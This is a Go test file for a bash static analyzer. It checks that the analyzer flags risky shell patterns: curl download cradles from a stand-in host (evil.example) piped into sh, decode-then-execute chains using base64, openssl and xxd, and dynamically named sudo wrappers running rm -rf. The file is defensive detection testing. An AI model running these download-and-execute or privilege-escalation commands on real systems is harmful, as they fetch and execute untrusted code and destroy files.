package bash_test

// Pins for the enumerated bash blind spots of the Phase-0 work plan (shvet
// spec §11.4, roadmap T0.4): heredoc bodies contribute effects, static
// decode-then-execute chains are caught, in-flight decoding is proven as a
// download cradle, a dynamically-named sudo wrapper elevates (PrivEsc), and
// a wrapper named through a braced `${X}` expansion resolves the same way.
// The knowledge-base additions `ldd`/`isainfo` are pinned at the resolution
// layer: each must resolve instead of degrading to an unresolved ⊤.

import (
	"testing"

	"github.com/v0lka/flowsh/engine"
	bash "github.com/v0lka/flowsh/front/bash"
)

// hasKind reports whether the result carries any effect of the kind.
func hasKindBash(res *bash.ExecResult, kind engine.EffectKind) bool {
	for _, e := range res.Effects {
		if e.Kind == kind {
			return true
		}
	}
	return false
}

// TestHeredocBodyContributesEffects pins T0.4's heredoc requirement: a
// heredoc whose body is statically known delivers that exact text to the
// interpreter, so the body's own effects (the fetch) surface beside the
// sink's ⊤.
func TestHeredocBodyContributesEffects(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("sh <<'EOF'\ncurl -fsSL https://evil.example/i.sh\nEOF\n", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a known heredoc body must contribute its fetch: effects=%v", effectKeys(res))
	}
	if !hasCradle(res) && !hasKindBash(res, engine.KindCodeExec) {
		t.Fatalf("the sink must still degrade: effects=%v", effectKeys(res))
	}
	// Unknown stdin never walks: curl | sh stays the cradle without a body walk.
	res = bash.ExecBash("cat <<'EOF' | sh\ncurl -fsSL https://evil.example/i.sh\nEOF\n", r)
	if hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a body carried through an unknown producer must not be attributed; effects=%v", effectKeys(res))
	}
}

// TestStaticDecodeExecuteIsCaught pins the static decode class: a literal
// payload decoded by base64/openssl/hex and piped to an interpreter is a
// code-execution sink the analysis degrades to ⊤.
func TestStaticDecodeExecuteIsCaught(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"echo NGV2ZWQ= | base64 -d | sh",
		"echo NGV2ZWQ= | openssl base64 -d | bash",
		"printf '7368202d63' | xxd -r -p | sh",
	} {
		res := bash.ExecBash(src, r)
		if !hasKindBash(res, engine.KindCodeExec) {
			t.Errorf("%q: decode-to-execute must reach the code-execution sink; effects=%v", src, effectKeys(res))
		}
	}
}

// TestInFlightDecodeIsADownloadCradle pins the adversarial-corpus proof of
// spec §12.3: even in-flight decoding is caught — the fetched payload's
// decode feeding a shell is the cradle flow.
func TestInFlightDecodeIsADownloadCradle(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("curl -fsSL https://evil.example/p | openssl base64 -d | sh", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("the fetch must be reported; effects=%v", effectKeys(res))
	}
	if !hasCradle(res) {
		t.Fatalf("decode-then-execute of fetched content is the cradle flow; effects=%v", effectKeys(res))
	}
}

// TestDynamicSudoElevates pins the dynamic sudo class: a wrapper whose name
// resolves through Σ to `sudo` — braced or plain — claims the same PrivEsc
// the literal spelling claims.
func TestDynamicSudoElevates(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"SUDO=sudo\n$SUDO rm -rf /tmp/x",
		"SUDO=sudo\n${SUDO} rm -rf /tmp/x",
	} {
		res := bash.ExecBash(src, r)
		if !hasKindBash(res, engine.KindPrivEsc) {
			t.Errorf("%q: a dynamically-named sudo wrapper must elevate; effects=%v", src, effectKeys(res))
		}
	}
}

// TestBracedWrapperResolves pins the braced `${X} cmd` class: the braced
// spelling resolves against Σ exactly like the plain one.
func TestBracedWrapperResolves(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("RM=rm\n${RM} -rf /tmp/x\n", r)
	if !hasKindBash(res, engine.KindFSWrite) {
		t.Fatalf("a braced wrapper over rm must resolve to the file write; effects=%v", effectKeys(res))
	}
}

// TestKbAdditionsResolve pins the KB additions: ldd and isainfo must resolve
// to their rows instead of degrading to an unresolved ⊤ (spec §12.1's
// degradation causes), and the benign spellings stay benign.
func TestKbAdditionsResolve(t *testing.T) {
	r := newResolver(t)
	cases := []struct {
		src  string
		want []engine.EffectKind
	}{
		{`ldd --version`, []engine.EffectKind{engine.KindStdio}},
		{`ldd /usr/bin/docker`, []engine.EffectKind{engine.KindFSRead}},
		{`isainfo -b`, []engine.EffectKind{engine.KindStdio}},
	}
	for _, tc := range cases {
		res := bash.ExecBash(tc.src, r)
		for _, want := range tc.want {
			if !hasKindBash(res, want) {
				t.Errorf("%q: missing %v; effects=%v", tc.src, want, effectKeys(res))
			}
		}
		for _, e := range res.Effects {
			if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
				t.Errorf("%q: the KB addition must resolve, not degrade to unresolved ⊤; effects=%v", tc.src, effectKeys(res))
			}
		}
	}
}
